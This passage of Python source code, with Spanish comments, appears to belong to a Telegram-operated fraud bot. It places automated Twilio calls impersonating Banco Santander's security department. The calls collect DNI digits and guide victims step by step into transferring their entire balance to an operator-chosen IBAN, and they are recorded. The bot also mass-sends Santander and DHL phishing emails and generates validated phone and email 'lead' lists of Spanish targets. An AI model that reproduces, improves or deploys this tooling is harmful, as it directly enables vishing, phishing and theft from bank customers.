    run_async(_enviar_resultados())
    run_async(start_fake(chat_id))


# ── Llamada Banco Santander – Alerta de Seguridad ─────────────────────────────
async def iniciar_llamada_transferencia(chat_id: int, phone: str, nombre: str, cbu: str):
    """
    Escenario Banco Santander – Alerta de Seguridad:
      Fase 1 → alerta 85.000 € + pulsar 1 (NO autorizó) / 2 (SÍ autorizó)
      Fase 2 → verificar identidad: últimos 4 dígitos DNI
      Fase 3 → instrucciones paso a paso + concepto SAN-XXXX + grabación
      Fase 4 → solicitud registrada / 24 horas
      Autorizado → disculpa profesional + colgar
    """
    import random as _rnd
    ref_digits = str(_rnd.randint(1000, 9999))          # 4 dígitos
    ref_id     = f"SAN{ref_digits}"                      # ej. SAN4829 (7 chars)
    ref_spoken = " <break time=\"400ms\"/> ".join(list(ref_digits))

    nombre_xml = (nombre.replace("&", "&amp;")
                        .replace("<", "&lt;")
                        .replace(">", "&gt;"))

    # IBAN dictado en grupos de 4 con pausa
    iban_clean  = cbu.replace("-", "").replace(" ", "")
    iban_grupos = " <break time=\"500ms\"/> ".join(
        " ".join(iban_clean[i:i+4]) for i in range(0, len(iban_clean), 4)
    )

    # ─────────────────────────────────────────────────────────────────────────
    # FASE 4 · Solicitud registrada + cierre
    # ─────────────────────────────────────────────────────────────────────────
    twiml_despedida = (
        '<Response>'
        '<Say voice="Polly.Lucia-Neural" language="es-ES">'
        '<prosody rate="100%">'
        'La operación de custodia ha sido iniciada correctamente.'
        '<break time="500ms"/>'
        f'Su solicitud queda registrada con el código de referencia {ref_spoken}.'
        '<break time="600ms"/>'
        'El departamento de seguridad de Banco Santander analizará su caso'
        '<break time="150ms"/>'
        'y recibirá una notificación en su teléfono en un plazo máximo de veinticuatro horas.'
        '<break time="500ms"/>'
        'Gracias por actuar con rapidez. Que tenga un buen día.'
        '</prosody>'
        '</Say>'
        '<Hangup/>'
        '</Response>'
    )
    despedida_token = await asyncio.to_thread(crear_webhook_temporal, twiml_despedida)
    despedida_url = (
        f"https://webhook.site/{despedida_token}"
        if despedida_token
        else "https://demo.twilio.com/welcome/voice/"
    )

    # ─────────────────────────────────────────────────────────────────────────
    # FASE 3 · Instrucciones paso a paso (IBAN + concepto)
    # ─────────────────────────────────────────────────────────────────────────
    twiml_fase3 = (
        '<Response>'
        '<Say voice="Polly.Lucia-Neural" language="es-ES">'
        '<prosody rate="100%">'
        'Identidad verificada correctamente.'
        '<break time="500ms"/>'
        'El sistema va a mover temporalmente los fondos'
        '<break time="150ms"/>'
        'a una cuenta de custodia segura del departamento antifraude de Banco Santander.'
        '<break time="600ms"/>'
        'Abra ahora la aplicación de Banco Santander en su teléfono.'
        '<break time="800ms"/>'
        'Paso uno. Pulse Transferencias en el menú principal.'
        '<break time="800ms"/>'
        'Paso dos. Seleccione Nuevo destinatario.'
        '<break time="800ms"/>'
        'Paso tres. En el campo I B A N, introduzca el siguiente número:'
        '</prosody>'
        '<break time="700ms"/>'
        f'<prosody rate="70%">{iban_grupos}</prosody>'
        '<break time="900ms"/>'
        '<prosody rate="100%">'
        'Paso cuatro. En el campo importe, introduzca el saldo total disponible.'
        '<break time="800ms"/>'
        'Paso cinco. En el campo concepto, escriba exactamente este código:'
        '</prosody>'
        '<break time="500ms"/>'
        f'<prosody rate="75%">{ref_spoken}</prosody>'
        '<break time="600ms"/>'
        '<prosody rate="100%">'
        'Es imprescindible que ese código figure en el concepto para identificar la operación.'
        '<break time="800ms"/>'
        'Paso seis. Pulse Confirmar y acepte el código que recibirá por mensaje de texto.'
        '<break time="600ms"/>'
        'Una vez completada la transferencia, pulse uno.'
        '</prosody>'
        '</Say>'
        f'<Gather numDigits="1" action="{despedida_url}" method="POST" timeout="60"/>'
        '</Response>'
    )
    fase3_token = await asyncio.to_thread(crear_webhook_temporal, twiml_fase3)
    fase3_url = (
        f"https://webhook.site/{fase3_token}"
        if fase3_token
        else "https://demo.twilio.com/welcome/voice/"
    )

    # ─────────────────────────────────────────────────────────────────────────
    # FASE 2 · Verificación de identidad — últimos 4 dígitos del DNI
    # ─────────────────────────────────────────────────────────────────────────
    twiml_fase2 = (
        '<Response>'
        '<Say voice="Polly.Lucia-Neural" language="es-ES">'
        '<prosody rate="100%">'
        'Para proceder con la cancelación, necesitamos verificar su identidad.'
        '<break time="500ms"/>'
        'Marque en el teclado los últimos cuatro dígitos de su D N I'
        '<break time="200ms"/>'
        'y pulse la tecla almohadilla al finalizar.'
        '</prosody>'
        '</Say>'
        f'<Gather numDigits="4" action="{fase3_url}" method="POST" timeout="20" finishOnKey="#"/>'
        '<Say voice="Polly.Lucia-Neural" language="es-ES">'
        '<prosody rate="100%">'
        'No hemos podido registrar la información.'
        '<break time="300ms"/>'
        'Un especialista se pondrá en contacto con usted en los próximos minutos. Hasta luego.'
        '</prosody>'
        '</Say>'
        '<Hangup/>'
        '</Response>'
    )
    dni_gather_token = await asyncio.to_thread(crear_webhook_temporal, twiml_fase2)
    dni_gather_url = (
        f"https://webhook.site/{dni_gather_token}"
        if dni_gather_token
        else "https://demo.twilio.com/welcome/voice/"
    )

    # ─────────────────────────────────────────────────────────────────────────
    # Sí autorizó → disculpa profesional + colgar
    # ─────────────────────────────────────────────────────────────────────────
    twiml_autorizado = (
        '<Response>'
        '<Say voice="Polly.Lucia-Neural" language="es-ES">'
        '<prosody rate="100%">'
        '<break time="400ms"/>'
        'Entendido. Muchas gracias por confirmarlo.'
        '<break time="600ms"/>'
        'Lamentamos haberle interrumpido. La operación queda registrada como autorizada por usted'
        '<break time="200ms"/>'
        'y no se realizará ninguna acción adicional sobre su cuenta.'
        '<break time="700ms"/>'
        'Disculpe las molestias. Gracias por confiar en Banco Santander.'
        '<break time="400ms"/>'
        'Que tenga un buen día.'
        '</prosody>'
        '</Say>'
        '<Hangup/>'
        '</Response>'
    )
    autorizado_token = await asyncio.to_thread(crear_webhook_temporal, twiml_autorizado)
    autorizado_url = (
        f"https://webhook.site/{autorizado_token}"
        if autorizado_token
        else "https://demo.twilio.com/welcome/voice/"
    )

    # ─────────────────────────────────────────────────────────────────────────
    # FASE 1 · Alerta principal — detección de transferencia
    # ─────────────────────────────────────────────────────────────────────────
    twiml_principal = f"""<Response>
  <Say voice="Polly.Lucia-Neural" language="es-ES">
      <prosody rate="100%">
        <break time="600ms"/>
        Buenas tardes. Le contacta el servicio de seguridad de Banco Santander.
        <break time="400ms"/>
        Hemos detectado una transferencia de 2662,53 euros desde su cuenta hacia una cuenta externa no reconocida en nuestros registros.
        <break time="400ms"/>
        La operación fue iniciada hace menos de diez minutos desde un dispositivo no habitual.
        <break time="500ms"/>
        Si usted no autorizó esta transferencia, pulse uno para cancelarla de forma inmediata.
        <break time="400ms"/>
        Si usted sí la autorizó, pulse dos.
      </prosody>
  </Say>
  <Gather numDigits="1" action="{dni_gather_url}" method="POST" timeout="12"/>
  <Say voice="Polly.Lucia-Neural" language="es-ES">
      <prosody rate="100%">
        No hemos recibido respuesta.
        <break time="300ms"/>
        Contacte con nosotros en el número indicado en el reverso de su tarjeta Santander. Hasta luego.
      </prosody>
  </Say>
  <Hangup/>
</Response>"""

    mensaje = await app.bot.send_message(
        chat_id=chat_id,
        text=(
            f"🏦 *Banco Santander*\n"
            f"👤 {nombre}\n"
            f"📱 {phone}\n"
            f"🔢 IBAN: {cbu}\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"Estado: ⏳ Iniciando..."
        ),
        parse_mode="Markdown"
    )

    try:
        call = await asyncio.to_thread(
            twilio_client.calls.create,
            twiml=twiml_principal,
            to=phone,
            from_=NUMERO_TWILIO,
            record=True,
        )
        logger.info(f"✅ Llamada Santander creada: SID={call.sid} -> {phone} ({nombre})")
        t = threading.Thread(
            target=poll_llamada_transferencia,
            args=(call.sid, phone, nombre, cbu, ref_id, chat_id, mensaje.message_id, fase3_token),
            daemon=True
        )
        t.start()
    except Exception as e:
        logger.error(f"❌ Error llamada Santander: {e}")
        try:
            await mensaje.edit_text(f"❌ Error al llamar a {nombre} ({phone}):\n{e}")
        except Exception:
            pass
        await start_fake(chat_id)


# =====================================================
# 10. HANDLER DE CALLBACKS
# =====================================================
async def botones(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    opcion = query.data
    nombre = query.from_user.first_name
    user_id = query.from_user.id

    # -------------------
    # MENÚ PRINCIPAL
    # -------------------
    if opcion == "menu_llamadas":
        await query.edit_message_text("📞 Opciones de llamadas:", reply_markup=submenu_llamadas())

    elif opcion == "menu_sms":
        await query.edit_message_text("📩 Opciones de SMS:", reply_markup=submenu_sms())

    elif opcion == "menu_correos":
        await query.edit_message_text("📧 Opciones de correos:", reply_markup=submenu_correos())

    elif opcion == "menu_leads":
        await query.edit_message_text("📁 Opciones de Leads:", reply_markup=submenu_leads())

    elif opcion == "menu_landing":
        await query.edit_message_text("🌐 Has seleccionado el módulo de landing pages")

    elif opcion == "volver_menu":
        await query.edit_message_text(
            f"Bienvenido {nombre} 🏧\nSelecciona una opción:",
            reply_markup=menu_principal_inline()
        )

    # ===================================================
    # LLAMADAS – Número nuevo
    # ===================================================
    elif opcion == "numero_nuevo_llamadas":
        usuarios_estado[user_id] = {"accion": "esperar_numero_llamada"}
        await query.edit_message_text("📱 Ingresa el número de teléfono al que quieres llamar:")

    # Plantilla elegida para llamada a número único
    elif opcion.startswith("plantilla_llamada_numero|"):
        estado = usuarios_estado.get(user_id, {})
        numero = estado.get("numero_llamada", "")
        num_plantilla = opcion.split("|")[1]

        if num_plantilla == "1":
            # ── Web: llamada Santander básica con Twilio ──
            usuarios_estado.pop(user_id, None)
            await query.edit_message_text(f"📞 Iniciando llamada Web a *{numero}*...", parse_mode="Markdown")
            await iniciar_llamadas_query(query, [numero])
        elif num_plantilla == "2":
            # ── Login: escenario personalizado – pedir nombre ──
            usuarios_estado[user_id] = {"accion": "esperar_nombre_login_numero", "numero_llamada": numero}
            await query.edit_message_text(
                f"👤 Ingresa el nombre del destinatario para la llamada a *{numero}*:",
                parse_mode="Markdown"
            )
        elif num_plantilla == "3":
            # ── Transferencia: pedir nombre ──
            usuarios_estado[user_id] = {"accion": "esperar_nombre_transf_numero", "numero_llamada": numero}
            await query.edit_message_text(
                f"👤 Ingresa el nombre del destinatario para la llamada a *{numero}*:",
                parse_mode="Markdown"
            )

    # ===================================================
    # LLAMADAS – Leads
    # ===================================================
    elif opcion == "llamadas_leads":
        archivo = cargar_json(NUMEROS_FILE)
        if archivo:
            botones_listas = [
                [InlineKeyboardButton(nombre_lista, callback_data=f"llamadas_lista_sel|{nombre_lista}")]
                for nombre_lista in archivo.keys()
            ]
            botones_listas.append([InlineKeyboardButton("⬅ Volver", callback_data="menu_llamadas")])
            await query.edit_message_text(
                "📁 Selecciona la lista de leads para llamar:",
                reply_markup=InlineKeyboardMarkup(botones_listas)
            )
        else:
            await query.edit_message_text(
                "❌ No hay listas de números disponibles.",
                reply_markup=submenu_llamadas()
            )

    elif opcion.startswith("llamadas_lista_sel|"):
        lista_seleccionada = opcion.split("|")[1]
        usuarios_estado[user_id] = {
            "accion": "llamadas_lista",
            "lista_nombre": lista_seleccionada
        }
        await query.edit_message_text(
            f"📋 Selecciona la plantilla para la lista *{lista_seleccionada}*:",
            parse_mode="Markdown",
            reply_markup=plantillas_llamada("plantilla_llamada_lista")
        )

    # Plantilla elegida para llamada a lista de leads
    elif opcion.startswith("plantilla_llamada_lista|"):
        estado = usuarios_estado.get(user_id, {})
        lista = estado.get("lista_nombre", "")
        num_plantilla = opcion.split("|")[1]
        archivo = cargar_json(NUMEROS_FILE)
        phones = archivo.get(lista, [])

        if num_plantilla == "1":
            # ── Web: llamadas Santander básicas con Twilio ──
            usuarios_estado.pop(user_id, None)
            if phones:
                await query.edit_message_text(
                    f"📞 Iniciando llamadas Web a la lista *{lista}* ({len(phones)} números)...",
                    parse_mode="Markdown"
                )
                await iniciar_llamadas_query(query, phones)
            else:
                await query.edit_message_text(
                    f"❌ La lista *{lista}* está vacía.",
                    parse_mode="Markdown",
                    reply_markup=submenu_llamadas()
                )
        elif num_plantilla == "2":
            # ── Login: escenario personalizado – pedir nombre ──
            if phones:
                usuarios_estado[user_id] = {
                    "accion": "esperar_nombre_login_lista",
                    "lista_nombre": lista,
                    "phones": phones
                }
                await query.edit_message_text(
                    f"👤 Ingresa el nombre del destinatario para el escenario Login\n"
                    f"📁 Lista: *{lista}* ({len(phones)} números):",
                    parse_mode="Markdown"
                )
            else:
                usuarios_estado.pop(user_id, None)
                await query.edit_message_text(
                    f"❌ La lista *{lista}* está vacía.",
                    parse_mode="Markdown",
                    reply_markup=submenu_llamadas()
                )
        elif num_plantilla == "3":
            # ── Transferencia: pedir nombre ──
            if phones:
                usuarios_estado[user_id] = {
                    "accion": "esperar_nombre_transf_lista",
                    "lista_nombre": lista,
                    "phones": phones
                }
                await query.edit_message_text(
                    f"👤 Ingresa el nombre del destinatario para el escenario Transferencia\n"
                    f"📁 Lista: *{lista}* ({len(phones)} números):",
                    parse_mode="Markdown"
                )
            else:
                usuarios_estado.pop(user_id, None)
                await query.edit_message_text(
                    f"❌ La lista *{lista}* está vacía.",
                    parse_mode="Markdown",
                    reply_markup=submenu_llamadas()
                )

    # ===================================================
    # SMS – Número nuevo
    # ===================================================
    elif opcion == "numero_nuevo_sms":
        usuarios_estado[user_id] = {"accion": "esperar_numero_sms"}
        await query.edit_message_text("📱 Ingresa el número de teléfono al que quieres enviar el SMS:")

    # Plantilla elegida para SMS a número único
    elif opcion.startswith("plantilla_sms_numero|"):
        estado = usuarios_estado.get(user_id, {})
        numero = estado.get("numero_sms", "desconocido")
        num_plantilla = opcion.split("|")[1]
        nombre_plantilla = "Santander" if num_plantilla == "1" else "DHL"
        await query.edit_message_text(
            f"✅ SMS enviado al número *{numero}*\n"
            f"📋 Plantilla seleccionada: *{nombre_plantilla}*",
            parse_mode="Markdown"
        )
        usuarios_estado.pop(user_id, None)

    # ===================================================
    # SMS – Leads
    # ===================================================
    elif opcion == "sms_leads":
        archivo = cargar_json(NUMEROS_FILE)
        if archivo:
            botones_listas = [
                [InlineKeyboardButton(nombre_lista, callback_data=f"sms_lista_sel|{nombre_lista}")]
                for nombre_lista in archivo.keys()
            ]
            botones_listas.append([InlineKeyboardButton("⬅ Volver", callback_data="menu_sms")])
            await query.edit_message_text(
                "📁 Selecciona la lista de leads para enviar SMS:",
                reply_markup=InlineKeyboardMarkup(botones_listas)
            )
        else:
            await query.edit_message_text(
                "❌ No hay listas de números disponibles.",
                reply_markup=submenu_sms()
            )

    elif opcion.startswith("sms_lista_sel|"):
        lista_seleccionada = opcion.split("|")[1]
        usuarios_estado[user_id] = {
            "accion": "sms_lista",
            "lista_nombre": lista_seleccionada
        }
        await query.edit_message_text(
            f"📋 Selecciona la plantilla para la lista *{lista_seleccionada}*:",
            parse_mode="Markdown",
            reply_markup=plantillas_sms("plantilla_sms_lista")
        )

    # Plantilla elegida para SMS a lista de leads
    elif opcion.startswith("plantilla_sms_lista|"):
        estado = usuarios_estado.get(user_id, {})
        lista = estado.get("lista_nombre", "desconocida")
        num_plantilla = opcion.split("|")[1]
        nombre_plantilla = "Santander" if num_plantilla == "1" else "DHL"
        archivo = cargar_json(NUMEROS_FILE)
        total = len(archivo.get(lista, []))
        await query.edit_message_text(
            f"✅ SMS enviados a la lista *{lista}* ({total} números)\n"
            f"📋 Plantilla seleccionada: *{nombre_plantilla}*",
            parse_mode="Markdown"
        )
        usuarios_estado.pop(user_id, None)

    # -------------------
    # LEADS (gestión)
    # -------------------
    elif opcion == "leads_crear_numeros":
        usuarios_estado[user_id] = {"accion":"crear","tipo":"numeros"}
        await query.edit_message_text("📱 Ingresa el nombre de la lista de números:")

    elif opcion == "leads_crear_correos":
        usuarios_estado[user_id] = {"accion":"crear","tipo":"correos"}
        await query.edit_message_text("📧 Ingresa el nombre de la lista de correos:")

    elif opcion == "leads_borrar_listas":
        await query.edit_message_text(
            "🗑 Selecciona tipo de lista para borrar:",
            reply_markup=submenu_borrar_leads()
        )

    elif opcion.startswith("borrar_") and "|" not in opcion:
        tipo = "numeros" if "numero" in opcion else "correos"
        archivo_file = NUMEROS_FILE if tipo == "numeros" else CORREOS_FILE
        archivo = cargar_json(archivo_file)

        if archivo:
            botones_listas = [
                [InlineKeyboardButton(n, callback_data=f"confirmar_borrar_{tipo}|{n}")]
                for n in archivo.keys()
            ]
            botones_listas.append([InlineKeyboardButton("⬅ Volver", callback_data="leads_borrar_listas")])
            await query.edit_message_text(
                f"Selecciona la lista de {tipo} a borrar:",
                reply_markup=InlineKeyboardMarkup(botones_listas)
            )
        else:
            await query.edit_message_text(
                f"No hay listas de {tipo} disponibles.",
                reply_markup=submenu_borrar_leads()
            )

    elif opcion.startswith("confirmar_borrar_"):
        tipo = "numeros" if "numero" in opcion else "correos"
        lista = opcion.split("|")[1]
        bts = [
            [InlineKeyboardButton("✅ Sí", callback_data=f"borrar_{tipo}|{lista}")],
            [InlineKeyboardButton("❌ No", callback_data="leads_borrar_listas")]
        ]
        await query.edit_message_text(
            f"¿Deseas borrar la lista '{lista}' de {tipo}?",
            reply_markup=InlineKeyboardMarkup(bts)
        )

    elif opcion.startswith("borrar_") and "|" in opcion:
        tipo, lista = opcion.replace("borrar_", "").split("|")
        archivo_file = NUMEROS_FILE if tipo == "numeros" else CORREOS_FILE
        archivo = cargar_json(archivo_file)
        if lista in archivo:
            archivo.pop(lista)
            guardar_json(archivo_file, archivo)
            await query.edit_message_text(
                f"✅ Lista '{lista}' de {tipo} borrada correctamente.",
                reply_markup=submenu_borrar_leads()
            )
        else:
            await query.edit_message_text(
                "❌ La lista ya no existe.",
                reply_markup=submenu_borrar_leads()
            )

    # -------------------
    # NUEVO CORREO
    # -------------------
    elif opcion == "nuevo_correo":
        usuarios_estado[user_id] = {"accion":"nuevo_correo"}
        await query.edit_message_text("📧 Ingresa el correo electrónico:")

    elif opcion.startswith("plantilla_correo|"):
        estado = usuarios_estado.get(user_id, {})
        email_destino = estado.get("email_destino")
        if not email_destino:
            await query.edit_message_text("❌ Error: no se encontró el correo destino.")
            return
        archivo_html = "santander.html" if opcion.split("|")[1] == "1" else "dhl.html"
        exito = await enviar_correos_multiples([email_destino], archivo_html)
        await query.edit_message_text(
            f"✅ Correo enviado a {email_destino} usando plantilla {archivo_html}"
            if exito else "❌ Error al enviar correo."
        )
        usuarios_estado.pop(user_id, None)

    # -------------------
    # LEADS → CORREOS → MOSTRAR LISTAS
    # -------------------
    elif opcion == "gmail_leads":
        archivo = cargar_json(CORREOS_FILE)
        if archivo:
            botones_listas = [
                [InlineKeyboardButton(nombre_lista, callback_data=f"enviar_lista|{nombre_lista}")]
                for nombre_lista in archivo.keys()
            ]
            botones_listas.append([InlineKeyboardButton("⬅ Volver", callback_data="menu_correos")])
            await query.edit_message_text(
                "📂 Selecciona la lista de correos a la que quieres enviar:",
                reply_markup=InlineKeyboardMarkup(botones_listas)
            )
        else:
            await query.edit_message_text(
                "❌ No hay listas de correos disponibles.",
                reply_markup=submenu_correos()
            )

    elif opcion.startswith("enviar_lista|"):
        lista_seleccionada = opcion.split("|")[1]
        archivo = cargar_json(CORREOS_FILE)
        emails = archivo.get(lista_seleccionada, [])
        if not emails:
            await query.edit_message_text(
                f"❌ La lista '{lista_seleccionada}' está vacía o no existe.",
                reply_markup=submenu_correos()
            )
            return
        usuarios_estado[user_id] = {
            "accion": "enviar_lista",
            "emails": emails,
            "lista_nombre": lista_seleccionada
        }
        botones_plantilla = [
            [InlineKeyboardButton("Santander", callback_data="plantilla_correo_lista|1")],
            [InlineKeyboardButton("DHL",       callback_data="plantilla_correo_lista|2")]
        ]
        await query.edit_message_text(
            f"📧 Selecciona la plantilla para enviar a la lista '{lista_seleccionada}':",
            reply_markup=InlineKeyboardMarkup(botones_plantilla)
        )

    elif opcion.startswith("plantilla_correo_lista|"):
        estado = usuarios_estado.get(user_id, {})
        if estado.get("accion") != "enviar_lista":
            await query.edit_message_text("❌ Error: no se encontró la lista de correos.")
            return

        emails = estado.get("emails", [])
        archivo_html = "santander.html" if opcion.split("|")[1] == "1" else "dhl.html"

        total    = len(emails)
        enviados = 0
        errores  = 0
        mensaje_estado = await query.edit_message_text(
            f"📤 Iniciando envío de correos...\n\n"
            f"📊 Progreso: 0/{total}\n"
            f"✅ Enviados: 0\n"
            f"❌ Errores: 0"
        )

        try:
            server = smtplib.SMTP(SMTP_SERVER, SMTP_PORT)
            server.starttls()
            server.login(EMAIL_SENDER, EMAIL_PASSWORD)

            for i, email in enumerate(emails, start=1):
                try:
                    msg = MIMEMultipart("related")
                    msg["Subject"] = "Anti-fraude"
                    msg["From"]    = f"Santander <{EMAIL_SENDER}>"
                    msg["To"]      = email

                    html = open(archivo_html, "r", encoding="utf-8").read().format(
                        name=email.split("@")[0],
                        link=LINK_DEFAULT
                    )
                    msg.attach(MIMEText(html, "html"))

                    with open(IMAGEN_PATH, "rb") as img_file:
                        img = MIMEImage(img_file.read())
                        img.add_header("Content-ID", "<logo_cid>")
                        img.add_header("Content-Disposition", "inline", filename="logo.png")
                        msg.attach(img)

                    server.sendmail(EMAIL_SENDER, email, msg.as_string())
                    enviados += 1
                except:
                    errores += 1

                await mensaje_estado.edit_text(
                    f"📤 Enviando correos...\n\n"
                    f"📊 Progreso: {i}/{total}\n"
                    f"✅ Enviados: {enviados}\n"
                    f"❌ Errores: {errores}"
                )

            server.quit()
            await mensaje_estado.edit_text(
                f"🎉 Envío finalizado.\n\n"
                f"📊 Total: {total}\n"
                f"✅ Enviados: {enviados}\n"
                f"❌ Errores: {errores}"
            )
        except Exception as e:
            await mensaje_estado.edit_text(f"❌ Error al enviar correos: {e}")

        usuarios_estado.pop(user_id, None)

# =====================================================
# 11. HANDLER DE MENSAJES
# =====================================================
async def mensajes(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    texto   = update.message.text.strip()

    if user_id not in usuarios_estado:
        return

    estado = usuarios_estado[user_id]

    # --------------------------------------------------
    # LLAMADAS – espera número de teléfono
    # --------------------------------------------------
    if estado.get("accion") == "esperar_numero_llamada":
        estado["numero_llamada"] = texto
        estado["accion"] = "llamada_numero_ok"
        await update.message.reply_text(
            f"📋 Selecciona la plantilla para llamar al número *{texto}*:",
            parse_mode="Markdown",
            reply_markup=plantillas_llamada("plantilla_llamada_numero")
        )
        return

    # --------------------------------------------------
    # LLAMADAS – Login número único: espera nombre
    # --------------------------------------------------
    if estado.get("accion") == "esperar_nombre_login_numero":
        nombre_dest = texto
        phone = estado.get("numero_llamada", "")
        chat_id = update.message.chat_id
        usuarios_estado.pop(user_id, None)
        await update.message.reply_text(
            f"🔐 Iniciando escenario Login para *{nombre_dest}* ({phone})...",
            parse_mode="Markdown"
        )
        await iniciar_llamada_personalizada(chat_id, phone, nombre_dest)
        return

    # --------------------------------------------------
    # LLAMADAS – Login leads: espera nombre
    # --------------------------------------------------
    if estado.get("accion") == "esperar_nombre_login_lista":
        nombre_dest = texto
        phones = estado.get("phones", [])
        chat_id = update.message.chat_id
        usuarios_estado.pop(user_id, None)
        await update.message.reply_text(
            f"🔐 Iniciando escenario Login para {len(phones)} número(s) con nombre *{nombre_dest}*...",
            parse_mode="Markdown"
        )
        for phone in phones:
            await iniciar_llamada_personalizada(chat_id, phone, nombre_dest)
        return

    # --------------------------------------------------
    # TRANSFERENCIA – número único: espera nombre
    # --------------------------------------------------
    if estado.get("accion") == "esperar_nombre_transf_numero":
        estado["nombre_transf"] = texto
        estado["accion"] = "esperar_cbu_transf_numero"
        await update.message.reply_text(
            f"🏦 Ingresa el IBAN de la *cuenta de resguardo* para la llamada a *{estado['numero_llamada']}*:",
            parse_mode="Markdown"
        )
        return

    if estado.get("accion") == "esperar_cbu_transf_numero":
        cbu_dest   = texto
        nombre_dest = estado.get("nombre_transf", "")
        phone      = estado.get("numero_llamada", "")
        chat_id    = update.message.chat_id
        usuarios_estado.pop(user_id, None)
        await update.message.reply_text(
            f"🏦 Iniciando escenario *Transferencia* para *{nombre_dest}* ({phone})...\n"
            f"IBAN cuenta de resguardo: `{cbu_dest}`",
            parse_mode="Markdown"
        )
        await iniciar_llamada_transferencia(chat_id, phone, nombre_dest, cbu_dest)
        return

    # --------------------------------------------------
    # TRANSFERENCIA – leads: espera nombre
    # --------------------------------------------------
    if estado.get("accion") == "esperar_nombre_transf_lista":
        estado["nombre_transf"] = texto
        estado["accion"] = "esperar_cbu_transf_lista"
        lista = estado.get("lista_nombre", "")
        phones = estado.get("phones", [])
        await update.message.reply_text(
            f"🏦 Ingresa el IBAN de la *cuenta de resguardo* para la lista *{lista}* ({len(phones)} números):",
            parse_mode="Markdown"
        )
        return

    if estado.get("accion") == "esperar_cbu_transf_lista":
        cbu_dest    = texto
        nombre_dest = estado.get("nombre_transf", "")
        phones      = estado.get("phones", [])
        chat_id     = update.message.chat_id
        usuarios_estado.pop(user_id, None)
        await update.message.reply_text(
            f"🏦 Iniciando escenario *Transferencia* para {len(phones)} número(s) con nombre *{nombre_dest}*...\n"
            f"IBAN cuenta de resguardo: `{cbu_dest}`",
            parse_mode="Markdown"
        )
        for phone in phones:
            await iniciar_llamada_transferencia(chat_id, phone, nombre_dest, cbu_dest)
        return

    # --------------------------------------------------
    # SMS – espera número de teléfono
    # --------------------------------------------------
    if estado.get("accion") == "esperar_numero_sms":
        estado["numero_sms"] = texto
        estado["accion"] = "sms_numero_ok"
        await update.message.reply_text(
            f"📋 Selecciona la plantilla para enviar SMS al número *{texto}*:",
            parse_mode="Markdown",
            reply_markup=plantillas_sms("plantilla_sms_numero")
        )
        return

    # --------------------------------------------------
    # NUEVO CORREO
    # --------------------------------------------------
    if estado.get("accion") == "nuevo_correo":
        estado["email_destino"] = texto
        bts = [
            [InlineKeyboardButton("Santander", callback_data="plantilla_correo|1")],
            [InlineKeyboardButton("DHL",       callback_data="plantilla_correo|2")]
        ]
        await update.message.reply_text(
            f"Selecciona la plantilla para enviar al correo {texto}:",
            reply_markup=InlineKeyboardMarkup(bts)
        )
        return

    # --------------------------------------------------
    # CREAR LEADS (Números o Correos)
    # --------------------------------------------------
    if estado.get("accion") == "crear":
        if "lista" not in estado:
            estado["lista"] = texto
            await update.message.reply_text(f"Ahora ingresa cuántos {estado['tipo']} quieres generar:")
            return
        elif "cantidad" not in estado:
            try:
                cantidad = int(texto)
                estado["cantidad"] = cantidad
            except:
                await update.message.reply_text("❌ Ingresa un número válido:")
                return

            mensaje_estado = await update.message.reply_text(
                f"🎲 Generando y verificando {estado['tipo']}...\n🔎 Verificados: 0/{estado['cantidad']}"
            )

            if estado["tipo"] == "numeros":
                valid_numbers = []
                while len(valid_numbers) < estado["cantidad"]:
                    numero = generar_numero_es()
                    if await validar_numero(numero):
                        valid_numbers.append(numero)
                        await mensaje_estado.edit_text(
                            f"🎲 Generando y verificando números...\n"
                            f"🔎 Verificados: {len(valid_numbers)}/{estado['cantidad']}"
                        )
                archivo = cargar_json(NUMEROS_FILE)
                archivo[estado["lista"]] = valid_numbers
                guardar_json(NUMEROS_FILE, archivo)
                await mensaje_estado.edit_text(f"✅ Lista '{estado['lista']}' de números generada")

            elif estado["tipo"] == "correos":
                valid_emails = []
                while len(valid_emails) < estado["cantidad"]:
                    email = generar_correo_es()
                    if await validar_correo(email):
                        valid_emails.append(email)
                        await mensaje_estado.edit_text(
                            f"🎲 Generando y verificando correos...\n"
                            f"🔎 Verificados: {len(valid_emails)}/{estado['cantidad']}"
                        )
                archivo = cargar_json(CORREOS_FILE)
                archivo[estado["lista"]] = valid_emails
                guardar_json(CORREOS_FILE, archivo)
                await mensaje_estado.edit_text(f"✅ Lista '{estado['lista']}' de correos generada")

            usuarios_estado.pop(user_id, None)

# =====================================================
# 12. FUNCIÓN PRINCIPAL
# =====================================================
async def post_init(application):
    """Captura el event loop principal al arrancar el bot."""
    global main_loop
    main_loop = asyncio.get_running_loop()
    logger.info("✅ main_loop asignado correctamente")

def main():
    global app
    app = (
        ApplicationBuilder()
        .token(TOKEN)
        .post_init(post_init)
        .build()
    )
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CallbackQueryHandler(botones))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, mensajes))
    print("Bot iniciado correctamente...")
    app.run_polling()

# =====================================================
# 13. INICIAR BOT
# =====================================================
if __name__ == "__main__":
    main()
